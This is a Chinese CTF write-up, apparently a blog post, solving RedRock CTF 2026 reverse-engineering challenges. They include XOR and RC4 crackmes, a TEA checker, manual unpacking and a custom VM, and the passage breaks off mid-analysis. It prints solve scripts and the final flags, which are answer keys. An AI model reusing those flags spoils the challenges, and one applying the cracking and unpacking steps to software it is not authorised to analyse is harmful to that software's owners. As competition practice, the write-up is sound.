---
title: RedRock CTF 2026 部分 Writeup
description: 打卡留念一下。
published: 2026-12-14
category: CTF
tags: [RedRock]
pinned: false
draft: false
---

## Reverse

### **[签到]试试逆向吧**

![](https://img.halfcity.top/2026/12/14/f0ab473c6d3b09d91584c29ea829c278.avif)

`flag{W3lc0me_t0_`

![](https://img.halfcity.top/2026/12/14/6c386bdf9175aa79705316dab52d8777.avif)

`1DA_Str1ngs_`

![](https://img.halfcity.top/2026/12/14/45ea316eacfe6878d397fa913514aa2e.avif)

这里是一个简单的异或加密，解出来的结果是：

`x0r_1s_3asy!}`

最后拼接起来：

```txt
flag{W3lc0me_t0_1DA_Str1ngs_x0r_1s_3asy!}
```

### [简单]乌龟壳

![](https://img.halfcity.top/2026/12/14/08c8650eb43781f820d1f48165e4cb3f.avif)

本来以为加壳了，结果是逗我玩

![](https://img.halfcity.top/2026/12/14/c4d2967a66df2f5b1389c3682f194c1c.avif)

```c
input[i % 2 - 2] ^ input[i]) == *((unsigned __int8 *)cipher + i)
```

似乎这里进行的是一个栈上的异或解密。

密文似乎是 `u[rPhRrDjhkXahaReJ` ，注意到栈上还有一个变量，似乎是密钥 `n14099 = 14099;`。

 `if ( ((unsigned __int8)Str[i % 2 - 2] ^ Str[i]) != *((unsigned __int8 *)u[rPhRrDjhkXahaReJ] + i) )`。

- 这里的 `Str` 是用户输入。
- 由于栈布局的原因（`Str` 在 `rsp+40h`，`n14099` 在 `rsp+38h`），`Str[i % 2 - 2]` 实际上在编译后指向了 `n14099` 这个整数所在的内存偏移。伪代码中的 `-2` 和 `-1` 索引本质上是取 `n14099` 的最低两个字节。

因此：

- 当 `i` 为偶数时（`i % 2 = 0`），与 `0x13` 异或。
- 当 `i` 为奇数时（`i % 2 = 1`），与 `0x37` 异或。

解密脚本如下：

```py
target = "u[rPhRrDjhkXahaReJ"

key = [0x13, 0x37]

flag = ""
for i in range(len(target)):
    flag += chr(ord(target[i]) ^ key[i % 2])

print(flag)
```

```txt
> python decrypt.py
flag{easy_xor_rev}
```

```txt
flag{easy_xor_rev}
```

### **[简单]神器之二**

![](https://img.halfcity.top/2026/12/14/e8e39191038202fbb249cd6d3f6ab78e.avif)

![](https://img.halfcity.top/2026/12/14/332c895ec352c5c7481ef1abfcec8801.avif)

有点像 crack，一路往下绕着 denied 走就行

![](https://img.halfcity.top/2026/12/14/d5657d924334de5284fe968045292b94.avif)

![](https://img.halfcity.top/2026/12/14/411ddada4937ba3959dc000d09bff237.avif)

![](https://img.halfcity.top/2026/12/14/6e7b0f48c11d32a82dbe4f8263efb1ff.avif)

![](https://img.halfcity.top/2026/12/14/26a771b55625bc7b24ea3b9695b9dd5c.avif)

可以看到最后程序自己将 flag 解密出来了：

```txt
007FFC58  007FFC67  "flag{dbg_1s_funn}"
```

```txt
flag{dbg_1s_funn}
```

### **[中等]RedRockBoom**

![](https://img.halfcity.top/2026/12/14/047f1e267c7913cf2fae5033f7025032.avif)

![](https://img.halfcity.top/2026/12/14/28920cdaae5f70b1bceb705273c27257.avif)

Kernel??

![](https://img.halfcity.top/2026/12/14/7437ce77d25a3caed8130845b0668751.avif)

有点牛了，那么直接去分析驱动吧。

![](https://img.halfcity.top/2026/12/14/7453eda1deeeac8a2ef7b61a071547d2.avif)

这应该是 kpm_exit，我们去找 kpm_init，简单改一下：

![](https://img.halfcity.top/2026/12/14/858e0954fd54b2bf7e10f94f593ad2c1.avif)

这里好像有一些意义不明的异或加密的数据？

但是这里的数据似乎根本就没有任何作用啊。

kpm 的结构无法被识别：

```c
hook_err_t hook_wrap(void *func, int32_t argno, void *before, void *after, void *udata);
```

```c
typedef struct hook_local_t {
    uint64_t data0;
    uint64_t data1;
    uint64_t data2;
    uint64_t data3;
    uint64_t data4;
    uint64_t data5;
    uint64_t data6;
    uint64_t data7;
} hook_local_t;

typedef struct hook_fargs1_t {
    void        *chain;       // 内部链指
    int         skip_origin;  // 设为非零，可在 before 回调中跳过原函数执行
    hook_local_t local;       // 8个槽位，用于在 before/after 回调间传递数据
    uint64_t    ret;          // 函数返回值，在 after 回调中读取或覆写
    uint64_t    arg0;         // 目标函数的第1个参数 (对应 argno = 1)
} hook_fargs1_t;
```

还原后应如下：

![](https://img.halfcity.top/2026/12/14/2f053ff3197c3279c2a2cd328f0ee4f1.avif)

![](https://img.halfcity.top/2026/12/14/d05e9604e413706de57e7e0760d8ccfc.avif)

正常的逻辑应如下：

```txt
__arm64_sys_getcwd
  └─> SYSC_getcwd()                    [fs/d_path.c]
        ├─ fs :  current->fs
        ├─ root: fs->root  (struct path)
        ├─ pwd:  fs->pwd  (struct path)
        ├─ d_path()
        └─ copy_to_user()
```

显然这里完全劫持了 getcwd 应有的功能，但是作用有点意义不明，所以还是从 apk 分析吧。

![](https://img.halfcity.top/2026/12/14/6abe153b6c1003a9a64442d8b5ef68a1.avif)

这里有提到一个 ShadowHook，原本是想到会有 hook native 库临时改密钥的操作，但是似乎驱动并没有提供相关的支持。

所以 color 学长是把自己的工具搬过来魔改了一下嘛 awa。

我们回到主线，去找 Check Flag Button 的 OnClick 绑定。

![](https://img.halfcity.top/2026/12/14/3eb1a15aa1221d555835029ae838e8d6.avif)

```java
ComposerKt.sourceInformationMarkerStart(composer1, 1699436940, "CC(remember):MainActivity.kt#9igjgp");
                boolean z = composer1.changedInstance(arr_b);
                MainActivityKt..ExternalSyntheticLambda1 mainActivityKt$$ExternalSyntheticLambda10 = composer1.rememberedValue();
                if(z || mainActivityKt$$ExternalSyntheticLambda10 == Composer.Companion.getEmpty()) {
                    mutableState6 = mutableState1;
                    mutableState7 = mutableState3;
                    mainActivityKt$$ExternalSyntheticLambda10 = () -> {
                        byte[] arr_b1 = StringsKt.substring(MainActivityKt.CheckFlagScreen$lambda$1(mutableState0), new IntRange(0, 35)).getBytes(Charsets.UTF_8);
                        Intrinsics.checkNotNullExpressionValue(arr_b1, "getBytes(...)");
                        if(Arrays.equals(Crypt.Companion.crypt(arr_b1), arr_b)) {
                            MainActivityKt.CheckFlagScreen$lambda$11(mutableState7, true);
                            MainActivityKt.CheckFlagScreen$lambda$5(mutableState6, "你找到了正确的路！但是真的找到了吗?");
                            return Unit.INSTANCE;
                        }

                        Process.killProcess(Process.myPid());
                        return Unit.INSTANCE;
                    };
                    composer1.updateRememberedValue(mainActivityKt$$ExternalSyntheticLambda10);
                }
                else {
                    mutableState6 = mutableState1;
                    mutableState7 = mutableState3;
                }
```

![](https://img.halfcity.top/2026/12/14/c9e71e4a415ee340b61f04c3f7f5b6e1.avif)

实现在 Native，OnLoad 时注册一个 crypt 方法。

![](https://img.halfcity.top/2026/12/14/93bef2860ff4d4f448be13f28f1a56e4.avif)

跳转到 entry 并进入函数体。

crypt 的参数没有被识别出来，看起来非常丑陋，我们自己设置类型然后重命名一下：

![](https://img.halfcity.top/2026/12/14/ce91c0d4da0067b88c4ceb15b1fed333.avif)

逻辑很清晰，接受密文然后加密，返回加密的结果。

![](https://img.halfcity.top/2026/12/14/2278bf65bb8c1846f9e1e5486aefddf6.avif)

```c
_QWORD *__fastcall sub_9E8(_QWORD *s, char *w31c0me7o, int n9)
{
  int32x4_t v3; // q0
  int32x4_t v4; // q1
  int32x4_t v5; // q2
  __int64 n128; // x9
  _QWORD *v7; // x8
  _QWORD *v8; // x10
  int32x4_t v9; // q3
  __int64 n1024; // x9
  unsigned __int8 v11; // w11
  int v12; // w10
  int v13; // w12
  char v14; // w13
  char v15; // w11
  __int64 v16; // x13

  v3.n128_u64[0] = 0x400000004LL;
  v3.n128_u64[1] = 0x400000004LL;
  v4.n128_u64[0] = 0x800000008LL;
  v4.n128_u64[1] = 0x800000008LL;
  v5 = (int32x4_t)xmmword_5E0;
  n128 = 0;
  v7 = s + 1;
  *s = 0;
  do
  {
    v8 = &s[n128];
    v9 = vaddq_s32(v5, v3);
    n128 += 4;
    *(int32x4_t *)(v8 + 1) = v5;
    v5 = vaddq_s32(v5, v4);
    *(int32x4_t *)(v8 + 3) = v9;
  }
  while ( n128 != 128 );
  n1024 = 0;
  v11 = 0;
  v12 = 0;
  do
  {
    v13 = *(_DWORD *)((char *)v7 + n1024);
    v14 = w31c0me7o[v12];
    v15 = v13 + v11;
    if ( v12 + 1 < n9 )
      ++v12;
    else
      v12 = 0;
    v11 = v14 + v15;
    v16 = 4LL * v11;
    *(_DWORD *)((char *)v7 + n1024) = *(_DWORD *)((char *)v7 + v16);
    n1024 += 4;
    *(_DWORD *)((char *)v7 + v16) = v13;
  }
  while ( n1024 != 1024 );
  return s;
}
```

`while ( n128 != 128 )` 这里有点像 RC4 的 KSA，这里在初始化 SBox。

不过感觉不太对，这里似乎是双向初始化的，没有执行 256 次，但是观察 `xmmword_5E0` 中依旧有 1 2 3 这样的痕迹。

所以猜测是编译器优化问题导致的，至少不一定被魔改了。

```c
unsigned int *__fastcall sub_A74(unsigned int *s, _BYTE *a2, int a3)
{
  unsigned int v3; // w8
  unsigned int v4; // w9
  _DWORD *v5; // x10
  __int64 v6; // x11
  __int64 v7; // x12
  int v8; // w13
  __int64 v9; // x14
  int v10; // w15

  v3 = *s;
  v4 = s[1];
  if ( a3 >= 1 )
  {
    v5 = s + 2;
    v6 = (unsigned int)a3;
    do
    {
      --v6;
      v3 = (unsigned __int8)(v3 + 1);
      v7 = v3;
      v8 = v5[v7];
      v4 = (unsigned __int8)(v8 + v4);
      v9 = v4;
      v10 = v5[v9];
      v5[v7] = v10;
      v5[v9] = v8;
      *a2++ ^= LOBYTE(v5[(unsigned __int8)(v10 + v8)]);
    }
    while ( v6 );
  }
  *s = v3;
  s[1] = v4;
  return s;
}
```

这是应该就是 RC4 的 PRGA，s 是初始化好的 SBox，随后根据它来派生字节流，不过编译器的优化导致看起来十分难受。

`arr_b` 是密文，网上追一下发现放在文件里面：

![](https://img.halfcity.top/2026/12/14/a1bdf993d3798efa4824caf3b40d77b0.avif)

不过这里就有点奇怪，那些莫名奇妙的提示是什么呢。

解密脚本：

```py
from Crypto.Cipher import ARC4

# Copy as Python - from 010 Editor - byte count: 36 (0x24)
CIPHERTEXT = b''.join([
    b'\x1F\x0E\x56\xC4\x16\x73\xBB\x61\x48\xA6\x34\x3F\x47\xBA\x38\xC3',
    b'\x38\x80\x40\x02\xDE\x48\xEF\x4D\xC4\xFD\xDF\x32\xE1\x71\xC7\x0A',
    b'\x2C\x78\xDF\x5D'])

KEY = b"w31c0me7o"

def rc4(data: bytes, key: bytes) -> bytes:
    return ARC4.new(key).decrypt(data)

if __name__ == "__main__":
    pt = rc4(CIPHERTEXT, KEY)
    print("[*] plaintext :", pt)
    print("[+] FLAG =", pt.decode())
```

```txt
> python decrypt.py
[*] plaintext : b'Redrock{F3ng_Hu4_Ca0_Chang_X1a_M14N}'
[+] FLAG = Redrock{F3ng_Hu4_Ca0_Chang_X1a_M14N}
```

```txt
Redrock{F3ng_Hu4_Ca0_Chang_X1a_M14N}
```

### **[简单]RedBoom**

![](https://img.halfcity.top/2026/12/14/db698f09a13addb6f04e1738107b0e29.avif)

666还有第二关，回忆一下之前在 kpm_init 里面好像看到了一些意义不明的加密来着，转念一想那个应该就是 flag 了。

加密的逻辑也很简单 0xFA 作为密钥，很有排面。

解密脚本：

```py
cipher = bytearray.fromhex("A89F9E8895999181B9BA94A58FA5B2CE9991A5CDB29FA5B19F88949F96C587")

flag = bytearray([b ^ 0xFA for b in cipher])

print("[+] FLAG = ", flag.decode())
```

```txt
> python decrypt.py
[+] FLAG =  Redrock{C@n_u_H4ck_7He_Kernel?}
```

```txt
Redrock{C@n_u_H4ck_7He_Kernel?}
```

### [中等] PyCod3

![](https://img.halfcity.top/2026/12/14/06e70104b332f28b6597a9c6c1b1e83d.avif)

使用了 PyInstaller 打包，解包一下：

```txt
>pyinstxtractor-ng pyocod3
[+] Processing pyocod3
[+] Pyinstaller version: 2.1+
[+] Python version: 3.14
[+] Length of package: 10153368 bytes
[+] Found 60 files in CArchive
[+] Beginning extraction...please standby
[+] Possible entry point: pyiboot01_bootstrap.pyc
[+] Possible entry point: pyi_rth_inspect.pyc
[+] Possible entry point: __init__.pyc
[+] Found 131 files in PYZ archive
[+] Successfully extracted pyinstaller archive: pyocod3

You can now use a python decompiler on the pyc files within the extracted directory
```

![](https://img.halfcity.top/2026/12/14/480d9a7027aed894e9cc3dc6de77972e.avif)

```py
# Decompiled with PyLingual (https://pylingual.io)
# Internal filename: '__init__.py'
# Bytecode version: 3.14rc3 (3627)
# Source timestamp: 1970-01-01 00:00:00 UTC (0)

from cryptolib import tea_encrypt, Flag, MagicKey
import struct
def Flag_Checker(flag: str) -> bool:
    who = 0
    __i_s__ = None
    miku = struct.unpack('<LLLL', MagicKey().encode())
    if flag.__len__() != 32:
        return False
    else:
        for f in struct.unpack('>QQQQ', flag.encode()):
            if tea_encrypt(f, miku, 32) != Flag[who]:
                return False
            else:
                who += 1
        return True
def main() -> None:
    """\nWannon a cup of Tea?\n"""
    i = input('Enter the flag: ')
    if Flag_Checker(i):
        print('Correct Flag!')
    else:
        print('Incorrect Flag!')
if __name__ == '__main__':
    main()
```

注意到有一个叫 `cryptolib.cpython-314-x86_64-linux-gnu.so` 的文件，我们需要它提供密钥和密文：

![](https://img.halfcity.top/2026/12/14/b1436dd0821c913e89cc4d0ee156cc9e.avif)

哦哦哦情况不妙，这是一个 rust 写的 PyO3 库，分析起来估计会比较麻烦，不过还好我们没必要分析里面的过程。

```bash
❯ uv python install 3.14
Installed Python 3.14.6 in 27ms
 + cpython-3.14.6-linux-x86_64-gnu (python3.14)
```

含泪下载一个 python 3.14。

尝试加载：

![](https://img.halfcity.top/2026/12/14/0cc8d371c6f8665b9207ec1dbe083353.avif)

非常好现在我们来进行一些基本的模块检查：

```py
print("Flag:", type(cryptolib.Flag), repr(cryptolib.Flag))
print("MagicKey:", type(cryptolib.MagicKey), repr(cryptolib.MagicKey()))
mk = cryptolib.MagicKey()
print("MagicKey():", repr(mk))
miku = struct.unpack('<LLLL', mk.encode())
print("miku:", miku)

print("tea_encrypt doc:", cryptolib.tea_encrypt.__doc__)
try:
    print("sig:", inspect.signature(cryptolib.tea_encrypt))
except Exception as e:
    print("sig unavailable:", e)

print("sample:", cryptolib.tea_encrypt(0, miku, 32))
```

```txt
Flag: <class 'list'> [6425320788372153527, 5075754602615190304, 12410678387566259704, 3379907529136075501]
MagicKey: <class 'builtin_function_or_method'> 'Welcome2RedRock!'
MagicKey(): 'Welcome2RedRock!'
miku: (1668048215, 845507951, 1382311250, 560685935)
tea_encrypt doc: Encrypt
sig: (data, key, rounds)
sample: 12717464766326224560
```

现在我们知道了密钥、密文和参数。

最后只需要知道 tea 加密具体的实现即可，显然我们非常不希望去直接看 rust 的反编译，所以我们可以基于 tea 的标准加密猜测一下实现。

如果不行我们再去直接分析加密函数。

原文件中的加密将 flag 拆分成了四个 QWORD `struct.unpack('>QQQQ', flag.encode())`。

如果是标准的加密流程我们唯一不清楚的就是拆分成两部分后后哪一部分先被使用，我们全部试一下，同时 key 也有可能重排，这个也加上然后以原加密函数的结果为权威：

```py
import cryptolib
import struct
from itertools import permutations

MASK = 0xFFFFFFFF
DELTA = 0x9E3779B9
ROUNDS = 32

def enc_block(v0, v1, key):
    k0, k1, k2, k3 = key
    s = 0
    for _ in range(ROUNDS):
        s = (s + DELTA) & MASK
        t = ((((v1 << 4) & MASK) + k0) & MASK) ^ ((v1 + s) & MASK) ^ ((((v1 >> 5) & MASK) + k1) & MASK)
        v0 = (v0 + t) & MASK
        t = ((((v0 << 4) & MASK) + k2) & MASK) ^ ((v0 + s) & MASK) ^ ((((v0 >> 5) & MASK) + k3) & MASK)
        v1 = (v1 + t) & MASK
    return v0, v1

def dec_block(v0, v1, key):
    k0, k1, k2, k3 = key
    s = (DELTA * ROUNDS) & MASK
    for _ in range(ROUNDS):
        t = ((((v0 << 4) & MASK) + k2) & MASK) ^ ((v0 + s) & MASK) ^ ((((v0 >> 5) & MASK) + k3) & MASK)
        v1 = (v1 - t) & MASK

        t = ((((v1 << 4) & MASK) + k0) & MASK) ^ ((v1 + s) & MASK) ^ ((((v1 >> 5) & MASK) + k1) & MASK)
        v0 = (v0 - t) & MASK

        s = (s - DELTA) & MASK
    return v0, v1

def split64(x, hi_first):
    if hi_first:
        return (x >> 32) & MASK, x & MASK
    else:
        return x & MASK, (x >> 32) & MASK

def join64(a, b, hi_first):
    if hi_first:
        return ((a & MASK) << 32) | (b & MASK)
    else:
        return ((b & MASK) << 32) | (a & MASK)

mk = cryptolib.MagicKey()
key = struct.unpack('<LLLL', mk.encode())
targets = list(cryptolib.Flag)

print("lib sample tea_encrypt(0):", cryptolib.tea_encrypt(0, key, ROUNDS))

key_variants = [key] + [p for p in permutations(key) if p != key]

solutions = []

for keyv in key_variants:
    for target_hi_first in (True, False):
        for f_hi_first in (True, False):
            fs = []
            ok = True

            for target in targets:
                tv0, tv1 = split64(target, target_hi_first)
                dv0, dv1 = dec_block(tv0, tv1, keyv)
                f = join64(dv0, dv1, f_hi_first)

                if cryptolib.tea_encrypt(f, key, ROUNDS) != target:
                    ok = False
                    break
                fs.append(f)

            if ok:
                flag_bytes = b''.join(f.to_bytes(8, 'big') for f in fs)
                solutions.append((keyv, target_hi_first, f_hi_first, flag_bytes))

print("solutions:", len(solutions))
for keyv, t_hi, f_hi, flag_bytes in solutions:
    print("key order:", keyv, "target_hi:", t_hi, "f_hi:", f_hi)
    print("raw:", flag_bytes)
    try:
        print("flag:", flag_bytes.decode())
    except Exception as e:
        print("decode failed:", e)
```

```bash
❯ uv run python try_decrypt.py
lib sample tea_encrypt(0): 12717464766326224560
solutions: 1
key order: (1668048215, 845507951, 1382311250, 560685935) target_hi: False f_hi: False
raw: b'Redrock{N0w_U_kNow_PyO3_4Nd_Tea}'
flag: Redrock{N0w_U_kNow_PyO3_4Nd_Tea}
```

得到了唯一解：

- key 没有被重排
- 加密采用小端序，即输入的低 32 位当 v0

这题直接魔功了

```txt
Redrock{N0w_U_kNow_PyO3_4Nd_Tea}
```

### **[中等]乌龟壳plus**

![](https://img.halfcity.top/2026/12/14/df5f5d994b52e226367d43b76c8c94a2.avif)

头部被魔改了，直接手撕吧。

pushad 后再栈顶设置硬件写入断点：

![](https://img.halfcity.top/2026/12/14/26e7ebf5175654f0db7978fb852e06a4.avif)

运行来到解压函数尾声：

![](https://img.halfcity.top/2026/12/14/c81f75ac2a802bd5d6a5eaf9047ab57f.avif)

下面的 jmp 即为大跳，目标地址就是 OEP：

![](https://img.halfcity.top/2026/12/14/c983a2225e883ed2d32ff824dd01bf94.avif)

来到 OEP 后 dump 一下：

![](https://img.halfcity.top/2026/12/14/d8ca3f88c32dbabbda9f499c18003ddf.avif)

![](https://img.halfcity.top/2026/12/14/006d4b1f3971bf420c5f7b901b07ec2e.avif)

这里 IDA 对栈内变量的解析有点问题：

```c
qmemcpy(cipher, "u[rPhTgQL^`huB}h", 16);
cipher[4] = 18941729;
n110 = 110;  // 这几个显然是一起的密文

n21 = 21; // 这是长度
```

这里核心的解密逻辑似乎和之前的那一题一致：

```c
(unsigned __int8)input[i % 2 - 2] ^ input[i]) != *((unsigned __int8 *)cipher + i)
```

其中 `i % 2 - 2` 根据奇偶选择密钥，而密钥的索引是 `-1 -2` 刚好就是就是前面的 `n14099 = 0x3713`

解密脚本如下：

```py
import struct

cipher = list(b"u[rPhTgQL^`huB}h")
cipher += list(struct.pack("<I", 18941729))
cipher += [110]

assert len(cipher) == 21

key = [0x13, 0x37]

# input[i] = cipher[i] ^ key[i % 2]
flag = bytes(cipher[i] ^ key[i % 2] for i in range(21))
print(flag.decode())

```

输出如下：

```txt
> python solve.py
flag{ctf_is_fun_2026}
```

```txt
flag{ctf_is_fun_2026}
```

### **[困难]vmmmm**

从 CRT 追到 main：

![](https://img.halfcity.top/2026/12/14/7aa9f8f04e47e62c5f09fea419f8c055.avif)

```c
__int64 __fastcall sub_1400016AB(void *a1, __int64 a2, void *Str)
{
  __int64 n9; // rax
  unsigned int v6; // eax
  _QWORD v7[7]; // [rsp+20h] [rbp-38h] BYREF

  memset(v7, 0, 32);
  while ( 1 )
  {
    v6 = *((_DWORD *)a1 + 2);
    *((_DWORD *)a1 + 2) = v6 + 1;
    n9 = *(unsigned __int8 *)(a2 + v6);
    if ( (unsigned __int8)n9 <= 9u )
      break;
    if ( (_BYTE)n9 != 0xFF )
      goto LABEL_17;
    n9 = ((__int64 __fastcall(void *, __int64, _QWORD *, __int64))sub_1400015C6)(a1, a2, v7, 206);
LABEL_5:
    if ( !(_DWORD)n9 )
      return n9;
  }
  if ( (_BYTE)n9 )
  {
    switch ( (char)n9 )
    {
      case 1:
        n9 = sub_140001440(a1: (__int64)a1, a2: a2, Str: (char *)Str, n49: 49);
        break;
      case 2:
        n9 = sub_140001440(a1: (__int64)a1, a2: a2, Str: (char *)Str, n49: 70);
        break;
      case 3:
        n9 = sub_1400014C8(a1, a2, n82: 82);
        break;
      case 4:
        n9 = sub_1400014C8(a1, a2, n82: 104);
        break;
      case 5:
        n9 = sub_1400014C8(a1, a2, n82: 121);
        break;
      case 6:
        n9 = sub_1400014C8(a1, a2, n82: 131);
        break;
      case 7:
        n9 = ((__int64 __fastcall(void *, __int64, _QWORD *, __int64))sub_1400015C6)(a1, a2, v7, 148);
        break;
      case 8:
        n9 = ((__int64 __fastcall(void *, __int64, _QWORD *, __int64))sub_1400015C6)(a1, a2, v7, 167);
        break;
      case 9:
        n9 = ((__int64 __fastcall(void *, __int64, _QWORD *, __int64))sub_1400015C6)(a1, a2, v7, 178);
        break;
    }
    goto LABEL_5;
  }
LABEL_17:
  *((_BYTE *)a1 + 13) = 0;
  return n9;
}
```

这里的 `sub_1400016AB` 应该是一个 vm 的 handler，那么 `qword_140003000` 应该就是字节码。

`vm` 一般由三个部分组成，一个是 `VMContext` 用于保存寄存器和其他上下文，`VMDispatcher` 负责将字节码分析并派遣到对应的 handler，最后就是 `VMHandler` 负责处理模拟的指令。

`vm` 一般是基于栈的，其中有一些特征，比如 `opcode` 和 `pc` 都可以很容易看出来。

#### VMDispatcher

基于上述的背景我们可以将调度器还原成这个样子：

![](https://img.halfcity.top/2026/12/14/8e56a312d10fc2d46c7e065201ecd447.avif)

```c
int __fastcall vmdispatch(_DWORD *vmcontext, unsigned __int8 *vmbytecode, void *Str)
{
  int op; // eax
  int pc; // eax
  _QWORD Buf1[7]; // [rsp+20h] [rbp-38h] BYREF

  memset(Buf1, 0, 32);
  while ( 1 )
  {
    pc = vmcontext[2];
    vmcontext[2] = pc + 1;
    op = vmbytecode[pc];
    if ( (unsigned __int8)op <= 9u )
      break;
    if ( (_BYTE)op != 0xFF )
      goto LABEL_17;
    op = sub_1400015C6(context: vmcontext, bytecode: vmbytecode, Buf1: Buf1, n0xB2: 206);
LABEL_5:
    if ( !op )
      return op;
  }
  if ( (_BYTE)op )
  {
    switch ( (char)op )
    {
      case 1:
        op = sub_140001440(context: vmcontext, bytecode: vmbytecode, Str: (char *)Str, n49: 49);
        break;
      case 2:
        op = sub_140001440(context: vmcontext, bytecode: vmbytecode, Str: (char *)Str, n49: 70);
        break;
      case 3:
        op = sub_1400014C8(context: vmcontext, bytecode: vmbytecode, n82: 0x52u);
        break;
      case 4:
        op = sub_1400014C8(context: vmcontext, bytecode: vmbytecode, n82: 0x68u);
        break;
      case 5:
        op = sub_1400014C8(context: vmcontext, bytecode: vmbytecode, n82: 0x79u);
        break;
      case 6:
        op = sub_1400014C8(context: vmcontext, bytecode: vmbytecode, n82: 0x83u);
        break;
      case 7:
        op = sub_1400015C6(context: vmcontext, bytecode: vmbytecode, Buf1: Buf1, n0xB2: 148);
        break;
      case 8:
        op = sub_1400015C6(context: vmcontext, bytecode: vmbytecode, Buf1: Buf1, n0xB2: 167);
        break;
      case 9:
        op = sub_1400015C6(context: vmcontext, bytecode: vmbytecode, Buf1: Buf1, n0xB2: 178);
        break;
    }
    goto LABEL_5;
  }
LABEL_17:
  *((_BYTE *)vmcontext + 13) = 0;
  return op;
}
```

这个三个函数很关键，他们含有若干个 handler，先修一下 sub_1400015C6 的参数然后根据 vmcontext 的记忆我们改一下变量的名字：

```c
int __fastcall sub_1400015C6(_DWORD *context, unsigned __int8 *bytecode, _BYTE *Buf1, __int64 branch)
{
  int v5; // ecx
  int result; // eax
  int op; // eax
  unsigned __int8 v8; // r8
  int v9; // eax
  __int64 v10; // rax

  if ( (_BYTE)branch == 0xB2 )
  {
    v9 = context[2];
    context[2] = v9 + 1;
    v10 = bytecode[v9];
    Buf1[(unsigned __int8)(*((_BYTE *)context + v10))++] = *((_BYTE *)context + 2);
    return 1;
  }
  if ( (unsigned __int8)branch <= 0xB2u )
  {
    if ( (_BYTE)branch == 0x94 )
    {
      op = context[2];
      context[2] = op + 1;
      v8 = bytecode[op];
      context[2] = op + 2;
      *((_BYTE *)context + 12) = bytecode[op + 1] == *((_BYTE *)context + v8);
      return 1;
    }
    if ( (_BYTE)branch == 0xA7 )
    {
      v5 = context[2];
      context[2] = v5 + 1;
      result = 1;
      if ( !*((_BYTE *)context + 12) )
      {
        context[2] = bytecode[v5];
        return 1;
      }
      return result;
    }
LABEL_14:
    CONTAINING_RECORD(context, vmcontext, pc)->gap0[9] = 0;
    return 0;
  }
  if ( (_BYTE)branch != 0xCE )
    goto LABEL_14;
  result = memcmp(Buf1: Buf1, Buf2: &Buf2_, Size: 0x18u);
  if ( result )
  {
    *((_BYTE *)context + 13) = 0;
    return 0;
  }
  else
  {
    *((_BYTE *)context + 13) = 1;
  }
  return result;
}

__int64 __fastcall sub_140001440(void *context, void *bytecode, char *Str, char n49)
{
  unsigned int v6; // ecx
  unsigned __int8 v7; // r9
  unsigned int v8; // ecx
  unsigned __int8 v9; // r10

  if ( n49 == 49 )
  {
    v6 = *((_DWORD *)context + 2);
    *((_DWORD *)context + 2) = v6 + 1;
    v7 = *((_BYTE *)bytecode + v6);
    *((_DWORD *)context + 2) = v6 + 2;
    *((_BYTE *)context + v7) = *((_BYTE *)bytecode + v6 + 1);
    return 1;
  }
  else if ( n49 == 70 )
  {
    v8 = *((_DWORD *)context + 2);
    *((_DWORD *)context + 2) = v8 + 1;
    v9 = *((_BYTE *)bytecode + v8);
    *((_DWORD *)context + 2) = v8 + 2;
    *((_BYTE *)context + v9) = Str[*((unsigned __int8 *)context + *((unsigned __int8 *)bytecode + v8 + 1))];
    return 1;
  }
  else
  {
    *((_BYTE *)context + 13) = 0;
    return 0;
  }
}

__int64 __fastcall sub_1400014C8(_DWORD *context, unsigned __int8 *bytecode, void *n82)
{
  int v4; // ecx
  unsigned __int8 v5; // r8
  int v7; // ecx
  unsigned __int8 v8; // r8
  int v9; // ecx
  unsigned __int8 v10; // r8
  int v11; // ecx
  unsigned __int8 v12; // r8

  if ( (_BYTE)n82 == 121 )
  {
    v11 = context[2];
    context[2] = v11 + 1;
    v12 = bytecode[v11];
    context[2] = v11 + 2;
    *((_BYTE *)context + v12) ^= bytecode[v11 + 1];
    return 1;
  }
  else
  {
    if ( (unsigned __int8)n82 > 0x79u )
    {
      if ( (_BYTE)n82 == 0x83 )
      {
        v7 = context[2];
        context[2] = v7 + 1;
        v8 = bytecode[v7];
        context[2] = v7 + 2;
        *((_BYTE *)context + v8) ^= *((_BYTE *)context + bytecode[v7 + 1]);
        return 1;
      }
    }
    else
    {
      if ( (_BYTE)n82 == 82 )
      {
        v9 = context[2];
        context[2] = v9 + 1;
        v10 = bytecode[v9];
        context[2] = v9 + 2;
        *((_BYTE *)context + v10) += bytecode[v9 + 1];
        return 1;
      }
      if ( (_BYTE)n82 == 104 )
      {
        v4 = context[2];
        context[2] = v4 + 1;
        v5 = bytecode[v4];
        context[2] = v4 + 2;
        *((_BYTE *)context + v5) -= bytecode[v4 + 1];
        return 1;
      }
    }
    *((_BYTE *)context + 13) = 0;
    return 0;
  }
}
```

随后我们逐步分析吧，感觉除了 vm 之外还有一点简单的控制流平坦化。

#### VM HALT

opcode 为 0x00 时没有任何 handler 会处理它。

因此会直接停机。

ABI：`[00]`

#### VM MOV

```c
  if ( n49 == 49 )
  {
    pc = *((_DWORD *)context + 2);
    *((_DWORD *)context + 2) = pc + 1;
    v7 = *((_BYTE *)bytecode + pc);
    *((_DWORD *)context + 2) = pc + 2;
    *((_BYTE *)context + v7) = *((_BYTE *)bytecode + pc + 1);
    return 1;
  }
```

ABI：`[01][reg][imm]`

将一个立即数移动到寄存器中。

#### VM LOAD

```c
  else if ( n49 == 70 )
  {
    pc = *((_DWORD *)context + 2);
    *((_DWORD *)context + 2) = pc + 1;
    v9 = *((_BYTE *)bytecode + pc);
    *((_DWORD *)context + 2) = pc + 2;
    *((_BYTE *)context + v9) = Str[*((unsigned __int8 *)context + *((unsigned __int8 *)bytecode + pc + 1))];
    return 1;
  }
```

ABI：`[02][dst][idxreg]`

- 语义：`reg[dst] = Str[reg[idxreg]]`，即**按寄存器里的索引读输入字符串**
- 访问：`ctx+8`、`ctx+dst`、`ctx+idx_reg`

#### VM ADD

```c
      if ( (_BYTE)n82 == 0x52 )
      {
        pc = context[2];
        context[2] = pc + 1;
        v10 = bytecode[pc];
        context[2] = pc + 2;
        *((_BYTE *)context + v10) += bytecode[pc + 1];
        return 1;
      }
```

ABI：`[03][reg][imm]`

- 语义：寄存器加法

#### VM SUB

```c
      if ( (_BYTE)n82 == 0x68 )
      {
        pc = context[2];
        context[2] = pc + 1;
        v5 = bytecode[v4];
        context[2] = pc + 2;
        *((_BYTE *)context + v5) -= bytecode[pc + 1];
        return 1;
      }
```

ABI：`[04][reg][imm]`

- 语义：寄存器减法

#### VM XOR IMM

```c
  if ( (_BYTE)n82 == 0x79 )
  {
    pc = context[2];
    context[2] = pc + 1;
    v12 = bytecode[pc];
